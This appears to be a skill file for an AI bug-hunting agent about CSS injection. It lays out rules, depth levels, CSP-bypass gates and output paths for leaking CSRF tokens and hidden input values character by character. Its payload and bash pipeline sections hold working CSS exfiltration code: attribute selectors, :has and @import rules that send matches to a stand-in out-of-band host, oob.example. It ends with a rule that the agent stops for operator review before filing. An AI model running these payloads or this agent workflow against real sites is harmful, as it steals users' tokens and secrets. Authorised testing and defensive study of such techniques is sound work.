---
name: hunt-css-injection
part: test
description: "Hunt CSS injection where HTML is injectable but scripts are blocked. Extracts tokens and sensitive attributes character by character with attribute selectors, @import, :has and background requests to an OOB listener. 中文触发词：CSS注入、样式注入、属性选择器、令牌泄露"
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-css-injection: style-based exfiltration

## MISSION
Find a context where arbitrary CSS is accepted, then build a selector oracle that leaks a value the attacker cannot read directly: a CSRF token, API key, hidden input, email, or text fragment.

## IRON RULES
1. Confirm CSS injection, not just HTML injection. A `<style>` block or `style` attribute must persist.
2. Choose the target element and attribute before writing selectors.
3. One bit per request: prefix match or substring match.
4. Use `background:url(https://oob/...)` or `@import` for the callback.
5. Test `:has()` for sibling and parent state.
6. A selector that matches nothing and one that matches everything are both controls.
7. The extracted value must be reconstructable from the callback sequence.

## DEPTH CONTRACT
- **L1** style persists → **L2** selector matches target → **L3** callback on match → **L4** full value extracted → **L5** secret or token used.
- Exhaustion: every injectable style context, every attribute selector, every character class.
- Re-entry: new render context, new token, new page.

## PAYLOADS
```html
<style>
input[name="csrf"][value^="a"] { background: url("https://oob.example/a"); }
input[name="csrf"][value^="b"] { background: url("https://oob.example/b"); }
</style>
```
```css
div:has(input[value^="a"]) { background: url("https://oob.example/has-a"); }
@import url("https://oob.example/import.css");
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; C="$O/css"; mkdir -p "$C"
for ch in a b c 0 1 2; do
  printf 'input[value^="%s"]{background:url("https://oob.example/%s")}\n' "$ch" "$ch" >> "$C/payload.css"
done
wc -l "$C/payload.css"
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | style stripped | test style attribute, SVG, CSS file upload |
| B | selector matches all | narrow with name, type or class |
| C | no callback | test `@import`, `background`, `list-style` |
| D | CSP blocks external | test inline data, relative path, allowed host |
| E | value extracted | verify against the raw DOM or token use |

## OUTPUT
```
$O/css/payload.css
$O/css/callbacks.tsv
$O/css/extracted.txt
```

## HANDOFF
XSS context -> `hunt-xss`; token use -> `hunt-csrf`; report -> `report-director`.

## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.
